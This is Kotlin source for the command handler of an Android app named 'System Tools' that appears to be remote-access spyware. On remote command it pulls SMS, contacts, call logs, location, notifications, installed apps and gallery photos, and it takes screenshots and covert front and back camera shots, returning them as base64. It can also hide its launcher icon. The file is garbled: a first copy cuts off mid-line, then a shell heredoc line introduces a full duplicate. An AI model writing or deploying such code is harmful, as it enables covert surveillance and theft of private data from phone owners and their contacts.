package com.sohan.systemtools

import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.ImageFormat
import android.hardware.camera2.*
import android.location.LocationManager
import android.media.ImageReader
import android.os.BatteryManager
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.provider.MediaStore
import android.util.Base64
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

object Commands {
    fun execute(ctx: Context, cmd: String, args: JSONObject): JSONObject {
        return when (cmd) {
            "ping" -> JSONObject().put("pong", System.currentTimeMillis())
            "get_battery" -> getBattery(ctx)
            "get_photos" -> getPhotos(ctx, args.optInt("limit", 10), args.optInt("quality", 85))
            "get_notifications" -> getNotifications()
            "clear_notifications" -> clearNotifications()
            "get_sms" -> getSms(ctx)
            "get_contacts" -> getContacts(ctx)
            "get_calllog" -> getCallLog(ctx)
            "get_location" -> getLocation(ctx)
            "get_apps" -> getApps(ctx)
            "screenshot" -> takeScreenshot()
            "camera_front" -> capturePhoto(ctx, true)
            "camera_back" -> capturePhoto(ctx, false)
            "hide_app" -> hideApp(ctx)
            "show_app" -> showApp(ctx)
            else -> JSONObject().put("error", "unknown command: $cmd")
        }
    }

    private fun getBattery(ctx: Context): JSONObject {
        val intent = ctx.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val level = intent?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
        val scale = intent?.getIntExtra(BatteryManager.EXTRA_SCALE, 100) ?: 100
        val status = intent?.getIntExtra(BatteryManager.EXTRA_STATUS, -1) ?: -1
        val charging = status == BatteryManager.BATTERY_STATUS_CHARGING || status == BatteryManager.BATTERY_STATUS_FULL
        val pct = if (scale > 0) level * 100 / scale else 0
        return JSONObject().put("level", pct).put("charging", charging)
    }

    private fun getPhotos(ctx: Context, limit: Int, quality: Int): JSONObject {
        val list = JSONArray()
        val uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI
        val proj = arrayOf(
            MediaStore.Images.Media._ID, MediaStore.Images.Media.DISPLAY_NAME,
            MediaStore.Images.Media.DATE_ADDED, MediaStore.Images.Media.SIZE
        )
        val cursor = ctx.contentResolver.query(uri, proj, null, null, "${MediaStore.Images.Media.DATE_ADDED} DESC")
        cursor?.use {
            var count = 0
            while (it.moveToNext() && count < limit) {
                val id = it.getLong(it.getColumnIndexOrThrow(MediaStore.Images.Media._ID))
                val name = it.getString(it.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME))
                val size = it.getLong(it.getColumnIndexOrThrow(MediaStore.Images.Media.SIZE))
                val added = it.getLong(it.getColumnIndexOrThrow(MediaStore.Images.Media.DATE_ADDED))
                val thumb = getThumbBase64(ctx, id, quality)
                list.put(JSONObject().put("id", id).put("name", name)
                    .put("size", size).put("added", added).put("thumb", thumb))
                count++
            }
        }
        return JSONObject().put("count", list.length()).put("photos", list)
    }

    private fun getThumbBase64(ctx: Context, imageId: Long, quality: Int): String {
        try {
            val thumbUri = android.content.ContentUris.withAppendedId(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI, imageId
            )
            val opts = BitmapFactory.Options()
            opts.inSampleSize = 2
            val bmp = ctx.contentResolver.openInputStream(thumbUri)?.use {
                BitmapFactory.decodeStream(it, null, opts)
            } ?: return ""
            val maxDim = 400
            val scale = minOf(maxDim.toFloat() / bmp.width, maxDim.toFloat() / bmp.height, 1f)
            val scaled = if (scale < 1f) Bitmap.createScaledBitmap(
                bmp, (bmp.width * scale).toInt(), (bmp.height * scale).toInt(), true
            ) else bmp
            val baos = ByteArrayOutputStream()
            scaled.compress(Bitmap.CompressFormat.JPEG, quality, baos)
            return Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP)
        } catch (e: Exception) { return "" }
    }

    private fun getNotifications(): JSONObject {
        val arr = JSONArray()
        for (n in NotificationListener.recent) {
            arr.put(JSONObject().put("app", n.packageName).put("title", n.title)
                .put("text", n.text).put("time", n.time))
        }
        return JSONObject().put("count", arr.length()).put("notifications", arr)
    }

    private fun clearNotifications(): JSONObject {
        NotificationListener.clearAll()
        return JSONObject().put("ok", true)
    }

    private fun getSms(ctx: Context): JSONObject {
        val arr = JSONArray()
        try {
            val cursor = ctx.contentResolver.query(
                android.provider.Telephony.Sms.CONTENT_URI,
                arrayOf("address", "body", "date"), null, null, "date DESC LIMIT 30"
            )
            cursor?.use {
                while (it.moveToNext()) {
                    arr.put(JSONObject().put("from", it.getString(0))
                        .put("body", it.getString(1)).put("date", it.getLong(2)))
                }
            }
        } catch (e: Exception) {}
        return JSONObject().put("count", arr.length()).put("sms", arr)
    }

    private fun getContacts(ctx: Context): JSONObject {
        val arr = JSONArray()
        try {
            val cursor = ctx.contentResolver.query(
                android.provider.Contacts

cat > app/src/main/java/com/sohan/systemtools/Commands.kt <<'EOF'
package com.sohan.systemtools

import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.ImageFormat
import android.hardware.camera2.*
import android.location.LocationManager
import android.media.ImageReader
import android.os.BatteryManager
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.provider.MediaStore
import android.util.Base64
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

object Commands {
    fun execute(ctx: Context, cmd: String, args: JSONObject): JSONObject {
        return when (cmd) {
            "ping" -> JSONObject().put("pong", System.currentTimeMillis())
            "get_battery" -> getBattery(ctx)
            "get_photos" -> getPhotos(ctx, args.optInt("limit", 10), args.optInt("quality", 85))
            "get_notifications" -> getNotifications()
            "clear_notifications" -> clearNotifications()
            "get_sms" -> getSms(ctx)
            "get_contacts" -> getContacts(ctx)
            "get_calllog" -> getCallLog(ctx)
            "get_location" -> getLocation(ctx)
            "get_apps" -> getApps(ctx)
            "screenshot" -> takeScreenshot()
            "camera_front" -> capturePhoto(ctx, true)
            "camera_back" -> capturePhoto(ctx, false)
            "hide_app" -> hideApp(ctx)
            "show_app" -> showApp(ctx)
            else -> JSONObject().put("error", "unknown command: $cmd")
        }
    }

    private fun getBattery(ctx: Context): JSONObject {
        val intent = ctx.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val level = intent?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
        val scale = intent?.getIntExtra(BatteryManager.EXTRA_SCALE, 100) ?: 100
        val status = intent?.getIntExtra(BatteryManager.EXTRA_STATUS, -1) ?: -1
        val charging = status == BatteryManager.BATTERY_STATUS_CHARGING || status == BatteryManager.BATTERY_STATUS_FULL
        val pct = if (scale > 0) level * 100 / scale else 0
        return JSONObject().put("level", pct).put("charging", charging)
    }

    private fun getPhotos(ctx: Context, limit: Int, quality: Int): JSONObject {
        val list = JSONArray()
        val uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI
        val proj = arrayOf(
            MediaStore.Images.Media._ID, MediaStore.Images.Media.DISPLAY_NAME,
            MediaStore.Images.Media.DATE_ADDED, MediaStore.Images.Media.SIZE
        )
        val cursor = ctx.contentResolver.query(uri, proj, null, null, "${MediaStore.Images.Media.DATE_ADDED} DESC")
        cursor?.use {
            var count = 0
            while (it.moveToNext() && count < limit) {
                val id = it.getLong(it.getColumnIndexOrThrow(MediaStore.Images.Media._ID))
                val name = it.getString(it.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME))
                val size = it.getLong(it.getColumnIndexOrThrow(MediaStore.Images.Media.SIZE))
                val added = it.getLong(it.getColumnIndexOrThrow(MediaStore.Images.Media.DATE_ADDED))
                val thumb = getThumbBase64(ctx, id, quality)
                list.put(JSONObject().put("id", id).put("name", name)
                    .put("size", size).put("added", added).put("thumb", thumb))
                count++
            }
        }
        return JSONObject().put("count", list.length()).put("photos", list)
    }

    private fun getThumbBase64(ctx: Context, imageId: Long, quality: Int): String {
        try {
            val thumbUri = android.content.ContentUris.withAppendedId(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI, imageId
            )
            val opts = BitmapFactory.Options()
            opts.inSampleSize = 2
            val bmp = ctx.contentResolver.openInputStream(thumbUri)?.use {
                BitmapFactory.decodeStream(it, null, opts)
            } ?: return ""
            val maxDim = 400
            val scale = minOf(maxDim.toFloat() / bmp.width, maxDim.toFloat() / bmp.height, 1f)
            val scaled = if (scale < 1f) Bitmap.createScaledBitmap(
                bmp, (bmp.width * scale).toInt(), (bmp.height * scale).toInt(), true
            ) else bmp
            val baos = ByteArrayOutputStream()
            scaled.compress(Bitmap.CompressFormat.JPEG, quality, baos)
            return Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP)
        } catch (e: Exception) { return "" }
    }

    private fun getNotifications(): JSONObject {
        val arr = JSONArray()
        for (n in NotificationListener.recent) {
            arr.put(JSONObject().put("app", n.packageName).put("title", n.title)
                .put("text", n.text).put("time", n.time))
        }
        return JSONObject().put("count", arr.length()).put("notifications", arr)
    }

    private fun clearNotifications(): JSONObject {
        NotificationListener.clearAll()
        return JSONObject().put("ok", true)
    }

    private fun getSms(ctx: Context): JSONObject {
        val arr = JSONArray()
        try {
            val cursor = ctx.contentResolver.query(
                android.provider.Telephony.Sms.CONTENT_URI,
                arrayOf("address", "body", "date"), null, null, "date DESC LIMIT 30"
            )
            cursor?.use {
                while (it.moveToNext()) {
                    arr.put(JSONObject().put("from", it.getString(0))
                        .put("body", it.getString(1)).put("date", it.getLong(2)))
                }
            }
        } catch (e: Exception) {}
        return JSONObject().put("count", arr.length()).put("sms", arr)
    }

    private fun getContacts(ctx: Context): JSONObject {
        val arr = JSONArray()
        try {
            val cursor = ctx.contentResolver.query(
                android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER
                ), null, null, null
            )
            cursor?.use {
                var count = 0
                while (it.moveToNext() && count < 50) {
                    arr.put(JSONObject().put("name", it.getString(0)).put("number", it.getString(1)))
                    count++
                }
            }
        } catch (e: Exception) {}
        return JSONObject().put("count", arr.length()).put("contacts", arr)
    }

    private fun getCallLog(ctx: Context): JSONObject {
        val arr = JSONArray()
        try {
            val cursor = ctx.contentResolver.query(
                android.provider.CallLog.Calls.CONTENT_URI,
                arrayOf(android.provider.CallLog.Calls.NUMBER, android.provider.CallLog.Calls.TYPE,
                    android.provider.CallLog.Calls.DATE, android.provider.CallLog.Calls.DURATION),
                null, null, "date DESC LIMIT 30"
            )
            cursor?.use {
                while (it.moveToNext()) {
                    arr.put(JSONObject().put("number", it.getString(0)).put("type", it.getInt(1))
                        .put("date", it.getLong(2)).put("duration", it.getLong(3)))
                }
            }
        } catch (e: Exception) {}
        return JSONObject().put("count", arr.length()).put("calls", arr)
    }

    private fun getLocation(ctx: Context): JSONObject {
        try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            if (loc != null) {
                return JSONObject().put("lat", loc.latitude).put("lng", loc.longitude).put("acc", loc.accuracy)
            }
        } catch (e: Exception) {}
        return JSONObject().put("error", "no location")
    }

    private fun getApps(ctx: Context): JSONObject {
        val arr = JSONArray()
        try {
            val pm = ctx.packageManager
            for (p in pm.getInstalledPackages(0)) {
                arr.put(JSONObject().put("package", p.packageName)
                    .put("app", p.applicationInfo?.loadLabel(pm)?.toString() ?: ""))
            }
        } catch (e: Exception) {}
        return JSONObject().put("count", arr.length()).put("apps", arr)
    }

    private fun takeScreenshot(): JSONObject {
        try {
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) {
                return JSONObject().put("error", "Android 11+ needed")
            }
            val bmp = ScreenshotService.capture()
                ?: return JSONObject().put("error", "Enable Accessibility for System Tools")
            val maxDim = 720
            val scale = minOf(maxDim.toFloat() / bmp.width, maxDim.toFloat() / bmp.height, 1f)
            val scaled = if (scale < 1f) Bitmap.createScaledBitmap(
                bmp, (bmp.width * scale).toInt(), (bmp.height * scale).toInt(), true
            ) else bmp
            val baos = ByteArrayOutputStream()
            scaled.compress(Bitmap.CompressFormat.JPEG, 85, baos)
            return JSONObject().put("image", Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP))
        } catch (e: Exception) {
            return JSONObject().put("error", e.message ?: "error")
        }
    }

    private fun capturePhoto(ctx: Context, front: Boolean): JSONObject {
        val latch = CountDownLatch(1)
        var result: String? = null
        try {
            val cm = ctx.getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val targetFacing = if (front) CameraCharacteristics.LENS_FACING_FRONT else CameraCharacteristics.LENS_FACING_BACK
            val cameraId = cm.cameraIdList.firstOrNull {
                cm.getCameraCharacteristics(it).get(CameraCharacteristics.LENS_FACING) == targetFacing
            } ?: return JSONObject().put("error", "no camera")

            val thread = HandlerThread("cam").also { it.start() }
            val handler = Handler(thread.looper)
            val chars = cm.getCameraCharacteristics(cameraId)
            val sizes = chars.get(CameraCharacteristics.SCALER_STREAM_CONFIGURATION_MAP)?.getOutputSizes(ImageFormat.JPEG)
            val size = sizes?.maxByOrNull { it.width * it.height } ?: return JSONObject().put("error", "no size")
            val reader = ImageReader.newInstance(size.width, size.height, ImageFormat.JPEG, 1)

            reader.setOnImageAvailableListener({ r ->
                val img = r.acquireLatestImage()
                if (img != null) {
                    val buf = img.planes[0].buffer
                    val bytes = ByteArray(buf.remaining())
                    buf.get(bytes)
                    img.close()
                    val bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
                    if (bmp != null) {
                        val maxDim = 800
                        val scale = minOf(maxDim.toFloat() / bmp.width, maxDim.toFloat() / bmp.height, 1f)
                        val scaled = if (scale < 1f) Bitmap.createScaledBitmap(
                            bmp, (bmp.width * scale).toInt(), (bmp.height * scale).toInt(), true
                        ) else bmp
                        val baos = ByteArrayOutputStream()
                        scaled.compress(Bitmap.CompressFormat.JPEG, 85, baos)
                        result = Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP)
                    }
                    latch.countDown()
                }
            }, handler)

            cm.openCamera(cameraId, object : CameraDevice.StateCallback() {
                override fun onOpened(camera: CameraDevice) {
                    val req = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE)
                    req.addTarget(reader.surface)
                    camera.createCaptureSession(listOf(reader.surface), object : CameraCaptureSession.StateCallback() {
                        override fun onConfigured(session: CameraCaptureSession) {
                            session.capture(req.build(), null, handler)
                        }
                        override fun onConfigureFailed(session: CameraCaptureSession) { latch.countDown() }
                    }, handler)
                }
                override fun onDisconnected(camera: CameraDevice) {}
                override fun onError(camera: CameraDevice, error: Int) { latch.countDown() }
            }, handler)

            latch.await(15, TimeUnit.SECONDS)
        } catch (e: Exception) {
            return JSONObject().put("error", e.message ?: "error")
        }
        return if (result != null) JSONObject().put("image", result) else JSONObject().put("error", "capture failed")
    }

    private fun hideApp(ctx: Context): JSONObject {
        try {
            val pm = ctx.packageManager
            val cn = ComponentName(ctx, MainActivity::class.java)
            pm.setComponentEnabledSetting(cn,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP)
            return JSONObject().put("ok", true)
        } catch (e: Exception) {
            return JSONObject().put("error", e.message ?: "error")
        }
    }

    private fun showApp(ctx: Context): JSONObject {
        try {
            val pm = ctx.packageManager
            val cn = ComponentName(ctx, MainActivity::class.java)
            pm.setComponentEnabledSetting(cn,
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP)
            return JSONObject().put("ok", true)
        } catch (e: Exception) {
            return JSONObject().put("error", e.message ?: "error")
        }
    }
}
